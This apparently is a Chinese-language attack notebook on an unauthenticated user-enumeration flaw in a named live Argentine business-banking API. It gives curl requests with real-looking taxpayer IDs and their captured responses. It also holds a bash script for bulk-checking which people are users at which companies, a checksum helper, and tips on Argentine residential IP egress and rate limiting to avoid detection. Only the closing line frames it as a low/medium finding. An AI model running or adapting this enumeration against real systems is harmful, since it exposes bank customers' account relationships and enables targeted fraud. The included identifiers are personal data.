# bee3 POST /usuarios-bee/rest-api/usuario —— 未认证用户存在性 oracle

## 0. 端点契约（从前端 live bundle chunk7247.js / chunk2109.js 还原）

```
POST https://<BEE3_HOST>/usuarios-bee/rest-api/usuario
Content-Type: application/json
Accept: application/json
X-Client-Version: 1.0.18
X-BeeRequest-ID: <uuid4>

{"contexto":"<contexto>","cuit":"<11位>","cuil":"<11位>","alias":"<字符串>"}
```

- `contexto`：租户/业务上下文标识（本例 `bmv`）。
- `alias`：**必填**。缺它时后端直接 NPE（HTTP 500 NullPointerException），会被误判为“接口不可用”。
- 无任何认证头 / Cookie / JWT 要求。

## 1. 结果差分

| 情形 | HTTP | body | 响应头 |
|---|---|---|---|
| (cuit,cuil,alias) 命中真实企业网银用户 | 200 | `{"codigoResultado":"00","descripcionResultado":"OK"}` | — |
| 校验位合法但用户不存在 / 人企不匹配 | 406 | `{"codigoResultado":"05","descripcionResultado":"Los datos ingresados son incorrectos."}` | `exception-message: Los datos ingresados son incorrectos.` + `exception-cause: ar.com.redlink.bee.dao.exception.UsuarioInexistenteException` |
| 缺 alias | 500 | NullPointerException | — |

要点：`exception-cause` 直接给出后端实现类
`ar.com.redlink.bee.dao.exception.UsuarioInexistenteException`，
证明 406/05 来自真实 DAO 查询（而不是参数校验失败），这一点让该差分可以作为可信的存在性判据。

返回体从不包含 usuario / email / jwtToken，只有业务码 —— 本接口的产出是“存在/不存在”，不是数据泄露。

## 2. 单发验证（命中）

```bash
curl -sS -i --noproxy '*' -x http://127.0.0.1:17890 \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json' \
  -H 'X-Client-Version: 1.0.18' \
  -H "X-BeeRequest-ID: $(uuidgen)" \
  --data '{"contexto":"bmv","cuit":"30700444038","cuil":"20132455547","alias":"zzbee14211"}' \
  https://bee3.redlink.com.ar/usuarios-bee/rest-api/usuario
```

实测回显：

```
HTTP/1.1 200 OK
{"codigoResultado":"00","descripcionResultado":"OK"}
```

## 3. 负控（校验位合法但不存在）

```bash
curl -sS -i --noproxy '*' -x http://127.0.0.1:17890 \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json' \
  --data '{"contexto":"bmv","cuit":"30712345671","cuil":"20123456786","alias":"zzbee14211"}' \
  https://bee3.redlink.com.ar/usuarios-bee/rest-api/usuario
```

实测回显：

```
HTTP/1.1 406 Not Acceptable
exception-message: Los datos ingresados son incorrectos.
exception-cause: ar.com.redlink.bee.dao.exception.UsuarioInexistenteException

{"codigoResultado":"05","descripcionResultado":"Los datos ingresados son incorrectos."}
```

第三个变体：真实企业 CUIT + 不属于该企业的真实自然人 CUIL

```
{"contexto":"bmv","cuit":"30561771347","cuil":"20132455547","alias":"zzbee14211"}
→ HTTP/1.1 406 Not Acceptable
  exception-cause: ar.com.redlink.bee.dao.exception.UsuarioInexistenteException
  {"codigoResultado":"05", ...}
```

说明校验的是“人—企业—用户”三元关系，不是单看 CUIT 或 CUIL。

## 4. 批量脚本（存在性枚举）

```bash
#!/usr/bin/env bash
# 输入：pairs.txt，每行 "cuit,cuil"
# 输出：每行 "cuit,cuil,00|05|ERR"
HOST=https://bee3.redlink.com.ar
EP=$HOST/usuarios-bee/rest-api/usuario
PROXY=http://127.0.0.1:17890

while IFS=, read -r cuit cuil; do
  [ -z "$cuit" ] && continue
  body=$(printf '{"contexto":"bmv","cuit":"%s","cuil":"%s","alias":"zzbee14211"}' "$cuit" "$cuil")
  resp=$(curl -sS -m 20 --noproxy '*' -x "$PROXY" \
    -H 'Content-Type: application/json' -H 'Accept: application/json' \
    -H 'X-Client-Version: 1.0.18' -H "X-BeeRequest-ID: $(uuidgen)" \
    --data "$body" "$EP" 2>/dev/null)
  code=$(printf '%s' "$resp" | sed -n 's/.*"codigoResultado":"\([0-9]*\)".*/\1/p')
  echo "$cuit,$cuil,${code:-ERR}"
  sleep 2
done < pairs.txt
```

- 判定：`00` = 该自然人是对应企业的 bee3 用户；`05` = 不存在或不匹配；`ERR` = 网络/风控。
- 限速建议 ≥2s/请求，串行；批量前先用已知命中 + 已知不存在两条做正负控。

## 5. 校验位（mod-11）自检

CUIT/CUIL 为 11 位，前 10 位 + 1 位校验位。校验位不合法时服务端也会返回 05，会与“用户不存在”混淆，因此批量前必须本地验位：

```python
def cuit_ok(n):
    w = [5,4,3,2,7,6,5,4,3,2]
    s = sum(int(d)*w[i] for i, d in enumerate(n[:10]))
    chk = 11 - s % 11
    chk = 0 if chk == 11 else 9 if chk == 10 else chk
    return chk == int(n[10])
```

## 6. 前置与失败排查

- **出口**：必须阿根廷 IP（住宅优先）。非 AR 出口常表现为超时 / 非标准报文 / WAF 页，而不是 00 或 05。
- **alias 必填**：缺 alias → 500 NullPointerException，不要据此判“接口挂”。
- **Accept/Content-Type** 都是 `application/json`。
- 本端点不返回 PII，别把 00 误读成“拿到了用户资料”；它只是存在性判定。
- 该端点仍是敏感面：可批量回答“某自然人是否在某企业网银开户”，属于典型 user-enumeration oracle + 内部异常泄露（low/medium）。